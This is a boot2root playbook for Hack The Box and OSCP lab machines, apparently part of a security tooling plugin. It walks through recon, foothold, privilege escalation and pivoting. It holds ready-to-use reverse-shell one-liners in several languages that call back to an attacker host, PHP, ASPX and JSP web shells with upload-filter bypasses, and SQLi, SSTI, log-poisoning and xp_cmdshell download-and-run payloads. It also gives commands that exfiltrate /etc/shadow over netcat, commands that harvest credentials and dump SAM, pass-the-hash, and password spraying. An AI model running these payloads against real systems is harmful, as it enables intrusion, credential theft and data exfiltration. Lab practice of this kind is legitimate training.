# Boot2root playbook - solve an HTB / OSCP box single-handed

A machine is not a CTF challenge: the goal is a full kill chain from an IP to
`root.txt`, tracking state across phases. Work the phases in order; when a phase
stalls, drop back to recon (see `ctf-recon-playbook.md`, the 5-rung ladder) and
enumerate harder. Pull prior art continuously:
`prior-art-query.py --corpus ~/.parvsec/prior-art/ctf-writeups --category active-directory|network --keyword "<service/CVE>"`.

---

## Phase 0 - Setup

```bash
echo '<IP>  box.htb' | sudo tee -a /etc/hosts   # vhosts only answer on a name
mkdir -p ~/htb/boxname && cd ~/htb/boxname
```
Two flags: `user.txt` (low-priv home) and `root.txt` (/root or C:\Users\Administrator\Desktop).
Keep a running notes file: open ports, versions, creds found, each vector tried.

## Phase 1 - Recon (never skip, never rush)

```bash
python3 {plugin_root}/scripts/ensure-tool.py nmap searchsploit gobuster ffuf
nmap -p- --min-rate 2000 -T4 -oN nmap-allports.txt <IP>        # ALL 65535 ports
nmap -sC -sV -p<open,ports> -oN nmap-services.txt <IP>          # scripts+versions
nmap -sU --top-ports 50 -oN nmap-udp.txt <IP>                   # UDP (SNMP/DNS/TFTP)
```
Never enumerate only the top-1000. HTB regularly hides the intended service on high ports.
For each open service: note exact product + version, run `searchsploit <product version>`.

## Phase 2 - Per-service enumeration

**Web (80/443/8080):**
```bash
whatweb http://<IP>
gobuster dir -u http://<IP> -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,html,bak -t 50
ffuf -u http://<IP> -H "Host: FUZZ.box.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fw <baseline>
curl -s http://<IP>/robots.txt http://<IP>/.git/HEAD http://<IP>/.env
wpscan --url http://<IP> --enumerate ap,at,u    # if WordPress
```

**SMB (445/139):**
```bash
netexec smb <IP> -u '' -p ''          # null session
netexec smb <IP> -u 'guest' -p ''     # guest
smbclient -L //<IP>/ -N; smbmap -H <IP>; enum4linux-ng -A <IP>
```

**Other services:**
```bash
ftp <IP>                              # 21: anonymous login; check upload->web exec chain
dig axfr @<IP> box.htb                # 53: zone transfer
snmpwalk -v2c -c public <IP> .        # 161: OIDs (processes: 1.3.6.1.2.1.25.4.2.1.2)
showmount -e <IP>                     # 111/2049: NFS; mount, check no_root_squash
redis-cli -h <IP> INFO               # 6379: Redis (try CONFIG GET dir, KEYS *)
ldapsearch -x -H ldap://<IP> -b "dc=box,dc=htb" -s sub "(objectclass=*)"  # 389
evil-winrm -i <IP> -u user -p pass   # 5985: WinRM
```

Windows domain present (Kerberos 88 / LDAP 389) -> AD track in `privesc-playbook.md`.

## Phase 3 - Foothold (get the first shell)

Priority: leaked/default creds -> known-CVE exploit (`searchsploit -m`) -> web vuln
(RCE/upload/SSTI/SQLi/LFI+log-poison/deserialization) -> password spray.

### 3a. Reverse shell one-liners

Start listener: `pwncat-cs -lp 4444` (preferred) or `rlwrap nc -lvnp 4444`.

```bash
# Bash
bash -i >& /dev/tcp/<LHOST>/4444 0>&1
bash -c 'bash -i >& /dev/tcp/<LHOST>/4444 0>&1'    # when bash -i alone fails

# Python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<LHOST>",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'

# PHP
php -r '$sock=fsockopen("<LHOST>",4444);exec("/bin/bash <&3 >&3 2>&3");'

# Netcat (mkfifo variant when -e unavailable)
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc <LHOST> 4444 >/tmp/f

# Perl
perl -e 'use Socket;$i="<LHOST>";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");'

# PowerShell (Windows)
powershell -nop -ep bypass -c "$c=New-Object System.Net.Sockets.TCPClient('<LHOST>',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s.Write(([text.encoding]::ASCII.GetBytes($r)),0,$r.Length)}"
# Base64 encode for quoting issues: echo '<cmd>' | iconv -t utf-16le | base64 -w0
```

**Gotcha:** If egress is filtered, try listeners on ports 80, 443, or 53.

### 3b. Web shell upload

```php
<?php system($_GET['cmd']); ?>                  // simplest PHP shell
<?php echo shell_exec($_REQUEST['cmd']); ?>     // GET or POST
```

| Bypass technique | Method |
|------------------|--------|
| Double extension | `shell.php.jpg` (Apache may parse as PHP) |
| Alt PHP extension | `.phtml`, `.php5`, `.phar`, `.inc` |
| Content-type spoof | Set `Content-Type: image/jpeg` on .php upload |
| Magic bytes | Prepend `GIF89a` (passes `getimagesize()` checks) |
| .htaccess | Upload `AddType application/x-httpd-php .jpg`, then upload `shell.jpg` |
| Case variation | `.pHp`, `.PHP`, `.Php` |
| Null byte (old PHP) | `shell.php%00.jpg` |

**ASPX** (IIS): `<%@ Page Language="C#" %><%Response.Write(new System.Diagnostics.Process(){StartInfo=new System.Diagnostics.ProcessStartInfo("cmd.exe","/c "+Request["cmd"]){RedirectStandardOutput=true,UseShellExecute=false}}.Start().StandardOutput.ReadToEnd());%>`

**JSP** (Tomcat): `<%Runtime.getRuntime().exec(request.getParameter("cmd"));%>`

### 3c. TTY stabilization

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'   # Step 1: spawn PTY
# Ctrl-Z                                           # Step 2: background shell
stty raw -echo; fg                                  # Step 3: raw terminal, resume
export TERM=xterm-256color; export SHELL=/bin/bash  # Step 4: fix env
stty rows 50 cols 200                               # Step 5: match your terminal size
```
**Gotcha:** If the terminal looks dead after `stty raw -echo`, type `reset` blindly + Enter.

### 3d. Common exploit patterns

**LFI to RCE (log poisoning):**
```bash
curl http://<IP>/page?file=../../../../../etc/passwd              # confirm LFI
curl -A '<?php system($_GET["cmd"]); ?>' http://<IP>/             # poison Apache access log
curl 'http://<IP>/page?file=../../../../../var/log/apache2/access.log&cmd=id'
# Alt log paths: /var/log/nginx/access.log, /var/log/auth.log (poison via: ssh '<?php system($_GET["cmd"]);?>'@<IP>)
```

**SQL injection to shell:**
```sql
-- MySQL (needs FILE priv + writable web dir)
' UNION SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE '/var/www/html/shell.php'-- -
-- MSSQL xp_cmdshell
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE;--
'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;--
'; EXEC xp_cmdshell 'powershell IEX(New-Object Net.WebClient).DownloadString(''http://<LHOST>/shell.ps1'')';--
-- PostgreSQL COPY
'; COPY (SELECT '<?php system($_GET["cmd"]); ?>') TO '/var/www/html/shell.php';--
```

**SSTI to RCE:**
```bash
# Detect: inject {{7*7}}, look for 49 in output
# Jinja2: {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
# Twig:   {{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
# Freemarker: <#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

**Deserialization:**
```bash
# Java (Base64 objects starting with rO0AB or hex AC ED 00 05)
java -jar ysoserial.jar CommonsCollections1 'bash -c {echo,<base64_revshell>}|{base64,-d}|{bash,-i}' | base64
# Try multiple ysoserial payloads; target must have the vulnerable library in classpath
```

## Phase 4 - Situational awareness (before escalating)

```bash
# Linux
id; sudo -l; uname -a; hostname; ip a; ss -tlnp; ps auxww
cat /etc/crontab; ls -la /etc/cron.d/ /etc/cron.daily/

# Windows
whoami /priv; whoami /all; systeminfo; netstat -ano; tasklist /v
net user; net localgroup administrators
```

### File transfer methods

**Linux target (pull from attacker running `python3 -m http.server 8000`):**
```bash
wget http://<LHOST>:8000/linpeas.sh -O /tmp/linpeas.sh
curl http://<LHOST>:8000/linpeas.sh -o /tmp/linpeas.sh
# No wget/curl: bash -c 'cat < /dev/tcp/<LHOST>/8000 > /tmp/file'
# Via nc: attacker: nc -lvnp 9001 < file  |  target: nc <LHOST> 9001 > /tmp/file
```

**Windows target:**
```powershell
certutil -urlcache -split -f http://<LHOST>:8000/file.exe C:\temp\file.exe
Invoke-WebRequest -Uri http://<LHOST>:8000/file.exe -OutFile C:\temp\file.exe
(New-Object Net.WebClient).DownloadFile('http://<LHOST>:8000/file.exe','C:\temp\file.exe')
# SMB (avoids AV on download tools): attacker: impacket-smbserver share . -smb2support
copy \\<LHOST>\share\file.exe C:\temp\
```

**Exfiltrate from target:**
```bash
# Linux: tar czf - /etc/shadow | nc <LHOST> 9001         (attacker: nc -lvnp 9001 > loot.tar.gz)
# Linux: base64 -w0 /etc/shadow                            (copy, decode on attacker)
# Windows: copy C:\temp\sam.save \\<LHOST>\share\          (via SMB)
```

### Credential harvesting

**Linux:**
```bash
cat ~/.bash_history ~/.zsh_history 2>/dev/null
ls -la ~/.ssh/; cat ~/.ssh/id_rsa 2>/dev/null
grep -rli 'password\|passwd\|pass=' /var/www/ /opt/ /home/ /etc/ 2>/dev/null | head -20
cat /var/www/html/wp-config.php /var/www/html/.env 2>/dev/null
cat /etc/mysql/debian.cnf ~/.my.cnf ~/.pgpass 2>/dev/null
find / -name "*.bak" -o -name "*.old" -o -name "*.kdbx" 2>/dev/null | head -20
find / -name ".git" -type d 2>/dev/null     # secrets in commit history
```

**Windows:**
```powershell
cmdkey /list                                       # saved credentials
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "password"
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /s
findstr /si "password" *.txt *.xml *.ini *.config
type C:\Windows\Panther\unattend.xml 2>nul
type C:\inetpub\wwwroot\web.config 2>nul
reg save HKLM\SAM C:\temp\sam & reg save HKLM\SYSTEM C:\temp\system
# Then: secretsdump.py -sam sam -system system LOCAL
```

**Reuse every credential on every service** (SSH, SMB, WinRM, FTP, web, DB).

### Automated enumerators
```bash
# Linux: linpeas.sh + pspy64 (catches cron without root)
chmod +x linpeas.sh && ./linpeas.sh | tee linpeas.out
./pspy64 -pf -i 1000
# Windows: winPEASx64.exe
```

## Phase 5 - Privilege escalation -> root/SYSTEM

Route to `data/privesc-playbook.md` and work its checklist. Quick wins:

```bash
# Linux
sudo -l                              # NOPASSWD -> GTFOBins
find / -perm -4000 -type f 2>/dev/null  # SUID -> GTFOBins
getcap -r / 2>/dev/null              # cap_setuid = instant root
# Windows
whoami /priv                         # SeImpersonate -> GodPotato/PrintSpoofer
.\GodPotato.exe -cmd "cmd /c whoami"
```

Escalate, confirm `id`=root / `SYSTEM`, grab `root.txt`.

## Phase 6 - Multi-host / pivot (if the box is a gateway)

### SSH tunneling
```bash
ssh -L 8080:internal:80 user@pivot       # local forward: access internal:80 at localhost:8080
ssh -R 4444:127.0.0.1:4444 user@pivot    # remote forward: expose attacker:4444 on pivot
ssh -D 1080 user@pivot                   # dynamic SOCKS: route all via pivot
# proxychains conf: socks5 127.0.0.1 1080
```

### Chisel (when SSH unavailable)
```bash
# Attacker: ./chisel server --reverse --port 8001
# Target:   ./chisel client <LHOST>:8001 R:socks
# Creates SOCKS5 at 127.0.0.1:1080 on attacker

# Forward specific port (target's localhost:3306 on attacker:3306):
# Target: ./chisel client <LHOST>:8001 R:3306:127.0.0.1:3306
```

### Ligolo-ng (most stable for multi-hop)
```bash
# Attacker setup:
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert -laddr 0.0.0.0:11601

# Target: ./agent -connect <LHOST>:11601 -ignore-cert

# In ligolo console: session -> start
# Attacker: sudo ip route add 10.10.10.0/24 dev ligolo
# Now access internal network directly, no proxychains needed
nmap -sT -Pn 10.10.10.50 -p 22,80,445
```

### Scanning through pivot
```bash
proxychains -q nmap -sT -Pn -p 22,80,445,3389,5985 <internal_IP>
# Gotcha: must use -sT (TCP connect), not -sS. Must use -Pn (ICMP won't traverse SOCKS).
proxychains -q netexec smb 10.10.10.0/24   # quick subnet host discovery
```

### Lateral movement
```bash
netexec smb <IP> -u admin -H <NTLM> -x 'type C:\Users\Administrator\Desktop\root.txt'
evil-winrm -i <IP> -u admin -H <NTLM>
psexec.py domain/admin@<IP> -hashes :<NTLM>
```

---

## Password spraying

```bash
# Check lockout policy FIRST
netexec smb <DC_IP> -u user -p pass --pass-pol

# NetExec (one password against user list, safe)
netexec smb <IP> -u users.txt -p 'Welcome1!' --no-bruteforce
netexec winrm <IP> -u users.txt -p 'Password123' --no-bruteforce
netexec ssh <IP> -u users.txt -p 'admin' --no-bruteforce

# Hydra (non-AD services)
hydra -L users.txt -p 'admin' ssh://<IP> -t 4
hydra -L users.txt -P passes.txt http-post-form "/login:user=^USER^&pass=^PASS^:Invalid" -t 10

# Kerbrute (fast AD spray, no Windows logon events)
kerbrute passwordspray -d domain.local --dc <DC_IP> users.txt 'Welcome1!'
kerbrute userenum -d domain.local --dc <DC_IP> usernames.txt
```

## Common default credentials

| Service | Username | Password |
|---------|----------|----------|
| Tomcat Manager | tomcat | tomcat, s3cret, admin |
| Jenkins | admin | admin (or unauthenticated /script) |
| Grafana | admin | admin |
| phpMyAdmin | root | (blank), root, toor |
| WordPress | admin | admin, password |
| MSSQL | sa | (blank), sa, password |
| MySQL | root | (blank), root, toor |
| PostgreSQL | postgres | postgres, password |
| MongoDB/Redis | (none) | (no auth by default) |
| Elasticsearch | elastic | changeme |
| SSH (IoT) | root | root, toor, admin |
| SNMP community | n/a | public, private |
| Webmin | admin | admin, password |
| Zabbix | Admin | zabbix |
| Apache Axis2 | admin | axis2 |

Always try blank passwords and username-as-password. HTB often reuses credentials
found in one service across other services and users.

---

## When stuck (the discipline)

A box is never "unsolvable"; it is under-enumerated. Work this checklist:

**1. Re-scan ports:**
```bash
nmap -p- --min-rate 1000 -T4 <IP>       # full TCP rescan
nmap -sU --top-ports 200 <IP>            # deeper UDP
```

**2. Go deeper on web:**
```bash
gobuster dir -u http://<IP> -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,asp,aspx,jsp,txt,bak,old -t 50
ffuf -u 'http://<IP>/page?FUZZ=test' -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -fw <baseline>
ffuf -u http://<IP> -H "Host: FUZZ.box.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -fw <baseline>
```

**3. Re-examine credentials:** Try every found password on every found username across
all services. Try username=password. Try blank passwords. Try company name + year.

**4. Look harder at existing data:**
```bash
grep -rn 'password\|secret\|key\|token' /var/www/ 2>/dev/null
exiftool *                               # author names become usernames
searchsploit <exact_product> <exact_version>   # re-check with exact strings
```

**5. Query the corpus:**
```bash
prior-art-query.py --corpus ~/.parvsec/prior-art/ctf-writeups --category network --keyword "<service_version>"
```

Record the vector that finally worked with `ctf-learn record-lesson --category recon`.
